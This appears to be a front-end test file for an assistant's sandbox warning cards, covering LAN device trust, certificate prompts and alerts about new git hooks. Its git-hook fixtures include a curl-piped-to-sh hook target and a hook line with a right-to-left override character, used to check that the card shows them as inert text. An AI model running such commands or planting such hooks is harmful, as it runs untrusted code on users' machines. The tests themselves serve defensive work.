import { act, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import i18n from "../i18n";

const request = vi.fn();
vi.mock("../api/client", async (original) => ({
  ...(await original<typeof import("../api/client")>()),
  request: (...args: unknown[]) => request(...args),
}));

import { ApiError } from "../api/client";
import type { ArslanServerMessage } from "../api/client.types";
import { toUiMessages } from "../api/adapters";
import { OPEN_SECTION_EVENT } from "../lib/sections";
import { initialArslanState, useArslanStore } from "../stores/arslanStore";
import SandboxCard from "./SandboxCard";

const frame = (x: Partial<Extract<ArslanServerMessage, { type: "sandbox_card" }>>) =>
  useArslanStore.getState().handleFrame({ type: "sandbox_card", card_id: "c1", kind: "lan_device", ...x } as ArslanServerMessage);
const cards = () => useArslanStore.getState().items.flatMap((it) => (it.sandboxCard ? [it.sandboxCard] : []));

/** The chat's card for each sandbox item, as OrchestratorChat renders it (through toUiMessages). */
function Chat() {
  const items = useArslanStore((s) => s.items);
  return <>{toUiMessages(items).map((m) => (m.sandboxCard ? <SandboxCard key={m.id} card={m.sandboxCard} /> : null))}</>;
}

describe("SBX settings: the chat cards (the mock, in Chinese)", () => {
  beforeAll(async () => { await i18n.changeLanguage("zh"); });
  afterAll(async () => { await i18n.changeLanguage("en"); });
  beforeEach(() => {
    request.mockReset();
    useArslanStore.setState(initialArslanState(), true);
  });

  it("a card comes from its frame only: once per id, one certificate card open at a time", () => {
    frame({ card_id: "a", addresses: ["192.168.1.20"], host: "nas.local" });
    frame({ card_id: "a", addresses: ["192.168.1.20"], host: "nas.local" });     // replayed
    frame({ card_id: "b", addresses: [] });                                       // a device card with no device
    frame({ card_id: "c", kind: "certificates" });
    frame({ card_id: "d", kind: "certificates" });
    frame({ card_id: "e", kind: "something_new" as never });                     // a kind this window doesn't know
    expect(cards()).toEqual([
      { cardId: "a", kind: "lan_device", host: "nas.local", addresses: ["192.168.1.20"], state: "open" },
      { cardId: "c", kind: "certificates", state: "open" },
    ]);
  });

  it("the certificate card opens Settings at the switch, and turns nothing on itself", () => {
    frame({ card_id: "cert", kind: "certificates" });
    render(<Chat />);
    expect(screen.getByTestId("sandbox-card-title")).toHaveTextContent("证书检查没通过");
    expect(screen.getByText("这条命令联网时要用 macOS 的证书检查，沙盒里默认不让用。打开「允许沙盒里的命令检查系统证书」后再试一次。"))
      .toBeInTheDocument();
    const asked: unknown[] = [];
    const listen = (e: Event) => asked.push((e as CustomEvent).detail);
    window.addEventListener(OPEN_SECTION_EVENT, listen);
    fireEvent.click(screen.getByRole("button", { name: "去设置打开" }));
    window.removeEventListener(OPEN_SECTION_EVENT, listen);
    expect(asked).toEqual([{ section: "settings", sub: "sandbox_certificates" }]);       // the switch's anchor
    expect(request).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole("button", { name: "不用" }));
    expect(screen.queryByTestId("sandbox-card")).toBeNull();
    expect(request).not.toHaveBeenCalled();
  });

  it("the device card shows the device as it will be pinned, and its click answers that card with that device", async () => {
    frame({ card_id: "card-7", host: "nas.local", addresses: ["192.168.1.20"] });
    render(<Chat />);
    expect(screen.getByTestId("sandbox-card-title")).toHaveTextContent("命令想连局域网里的设备 nas.local（192.168.1.20）");
    expect(screen.getByText("沙盒里的命令默认连不了局域网。信任这台设备后，它的所有端口都能连，随时能在设置里删掉。")).toBeInTheDocument();
    request.mockResolvedValueOnce({ devices: [{ host: "nas.local", address: "192.168.1.20" }] });
    await act(async () => { fireEvent.click(screen.getByRole("button", { name: "信任这台设备" })); });
    expect(request).toHaveBeenCalledWith("/sandbox/cards/card-7",
      { method: "POST", body: JSON.stringify({ trust: true, host: "nas.local", addresses: ["192.168.1.20"] }) });
    expect(await screen.findByText("这台设备现在已经被信任，再试一次就能连。")).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "信任这台设备" })).toBeNull();
    expect(cards()[0].state).toBe("trusted");
  });

  it("a device reached by its IP is shown as that IP, and is answered with no name", async () => {
    frame({ card_id: "card-8", addresses: ["192.168.1.20"] });
    render(<Chat />);
    expect(screen.getByTestId("sandbox-card-title")).toHaveTextContent("命令想连局域网里的设备 192.168.1.20");
    request.mockResolvedValueOnce({ devices: [{ address: "192.168.1.20" }] });
    await act(async () => { fireEvent.click(screen.getByTestId("sandbox-card-trust")); });
    expect(request).toHaveBeenCalledWith("/sandbox/cards/card-8",
      { method: "POST", body: JSON.stringify({ trust: true, host: null, addresses: ["192.168.1.20"] }) });
  });

  it.each([404, 409])("a card the server no longer holds (%s) says so and keeps its button", async (status) => {
    frame({ card_id: "gone", addresses: ["192.168.1.20"] });
    render(<Chat />);
    request.mockRejectedValueOnce(new ApiError("x", status, { code: status === 404 ? "not_pending" : "not_shown" }));
    await act(async () => { fireEvent.click(screen.getByTestId("sandbox-card-trust")); });
    expect(await screen.findByRole("alert")).toHaveTextContent("这张卡已经失效了，可以在设置里加这台设备。");
    expect(screen.getByTestId("sandbox-card-trust")).toBeInTheDocument();
    expect(cards()[0].state).toBe("open");
  });

  it("「不用」 lets the device card go on the server too, and puts it away", async () => {
    frame({ card_id: "card-9", addresses: ["192.168.1.20"] });
    render(<Chat />);
    request.mockResolvedValueOnce({ devices: [] });
    fireEvent.click(screen.getByRole("button", { name: "不用" }));
    await waitFor(() => expect(request).toHaveBeenCalledWith("/sandbox/cards/card-9",
      { method: "POST", body: JSON.stringify({ trust: false }) }));
    expect(screen.queryByTestId("sandbox-card")).toBeNull();
  });
});

describe("SBX settings: the chat cards in English", () => {
  beforeEach(() => useArslanStore.setState(initialArslanState(), true));

  it("names the switch as Settings does", async () => {
    await i18n.changeLanguage("en");
    frame({ card_id: "cert", kind: "certificates" });
    frame({ card_id: "lan", addresses: ["10.0.0.9"] });
    render(<Chat />);
    expect(screen.getByText(/Turn on “Allow system certificate checks in the sandbox”, then try again\./)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Turn it on in Settings" })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Trust this device" })).toBeInTheDocument();
    expect(screen.getAllByRole("button", { name: "Not now" })).toHaveLength(2);
  });
});

describe("#1266 row 12: a turn's git hooks card", () => {
  const items = [
    { kind: "repository", path: "x.git" },
    { kind: "hook", path: "x.git/hooks/post-receive", lines: ["#!/bin/sh", "echo \\u{202E}stand-in"] },
    { kind: "hooks_path", path: "app/.git/config", target: "/w/app/.githooks" },
  ];
  const git = (x: Record<string, unknown> = {}) => frame({ kind: "git_hooks", card_id: "g1", folder: "/w", items, ...x } as never);
  beforeAll(async () => { await i18n.changeLanguage("en"); });
  beforeEach(() => {
    request.mockReset();
    useArslanStore.setState(initialArslanState(), true);
  });

  it("names each path, shows a hook's lines as text, and says what each answer does before it is clicked", () => {
    git();
    render(<Chat />);
    expect(screen.getByTestId("sandbox-card-title")).toHaveTextContent("New git hooks or repositories in /w");
    expect(screen.getAllByTestId("git-hooks-entry").map((li) => li.textContent)).toEqual([
      "New repository: x.git", "Hook: x.git/hooks/post-receive#!/bin/sh\necho \\u{202E}stand-in",
      "Sets core.hooksPath: app/.git/config → /w/app/.githooks"]);
    expect(screen.getByText(/Arslan didn't move or change anything\. Until you've looked, don't run git/)).toBeInTheDocument();
    expect(screen.getByText("Nothing changes. Arslan won't ask about these again unless they change.")).toBeInTheDocument();
    expect(screen.getByText(/^Arslan deletes nothing\. Delete them yourself; until they're gone, this card comes back/))
      .toBeInTheDocument();
  });

  it.each([[true, "git-hooks-keep", "kept", "Kept."], [false, "git-hooks-delete", "deleting", "Arslan deleted nothing."]])(
    "an answer (keep=%s) goes to this card over REST and the card says what happened", async (keep, button, state, said) => {
      git();
      render(<Chat />);
      request.mockResolvedValueOnce({ ok: true });
      await act(async () => { fireEvent.click(screen.getByTestId(button as string)); });
      expect(request).toHaveBeenCalledWith("/sandbox/git-cards/g1", { method: "POST", body: JSON.stringify({ keep }) });
      expect(cards()[0].state).toBe(state);
      expect(screen.getByTestId("git-hooks-answered")).toHaveTextContent(said as string);
      expect(screen.queryByTestId("git-hooks-keep")).toBeNull();
    });

  it("a card the server no longer holds says so and keeps its buttons", async () => {
    git();
    render(<Chat />);
    request.mockRejectedValueOnce(new ApiError("x", 404, { code: "not_pending" }));
    await act(async () => { fireEvent.click(screen.getByTestId("git-hooks-keep")); });
    expect(await screen.findByRole("alert")).toHaveTextContent("This card is no longer valid.");
    expect(cards()[0].state).toBe("open");
  });

  it("a frame with nothing to name adds no card, and a newer card for the same folder puts the open one away", () => {
    git({ card_id: "empty", items: [] });
    expect(cards()).toEqual([]);
    git();
    git();                                                  // replayed
    git({ card_id: "g2" });
    git({ card_id: "other", folder: "/elsewhere" });
    expect(cards().map((c) => [c.cardId, c.state])).toEqual([["g1", "dismissed"], ["g2", "open"], ["other", "open"]]);
  });

  it("#1267 review: a cut preview says so, the rest are counted, and only strings reach the card", () => {
    git({ more: 10, items: [
      { kind: "hook", path: "a/.git/hooks/pre-push", lines: ["echo 1", 7, { x: 1 }, "echo 2"], cut: true },
      { kind: "config_hook", path: "a/.git/config", target: "zz: curl stand-in | sh", extra: "<b>x</b>" },
    ] });
    render(<Chat />);
    expect(screen.getAllByTestId("git-hooks-entry").map((li) => li.textContent)).toEqual([
      "Hook: a/.git/hooks/pre-pushecho 1\necho 2Only the start of the file is shown.",
      "Defines a hook in the settings: a/.git/config → zz: curl stand-in | sh"]);
    expect(screen.getByTestId("git-hooks-more")).toHaveTextContent("10 more aren't listed here.");
    expect(cards()[0].entries).toEqual([
      { kind: "hook", path: "a/.git/hooks/pre-push", lines: ["echo 1", "echo 2"], cut: true },
      { kind: "config_hook", path: "a/.git/config", target: "zz: curl stand-in | sh" }]);
  });

  it("#1267 review: a walk that stopped short with nothing to name gets a card of its own, answered with OK", async () => {
    git({ card_id: "p1", items: [], partial: "more than 30000 folders" });
    render(<Chat />);
    expect(screen.getByTestId("sandbox-card-title")).toHaveTextContent("Arslan couldn't look through every folder in /w");
    expect(screen.getByText(/more than 30000 folders/)).toBeInTheDocument();
    expect(screen.queryByTestId("git-hooks-keep")).toBeNull();
    request.mockResolvedValueOnce({ ok: true });
    await act(async () => { fireEvent.click(screen.getByTestId("git-hooks-ok")); });
    expect(request).toHaveBeenCalledWith("/sandbox/git-cards/p1", { method: "POST", body: JSON.stringify({ keep: true }) });
    expect(screen.getByTestId("git-hooks-answered")).toHaveTextContent("Arslan won't say this again");
  });
});
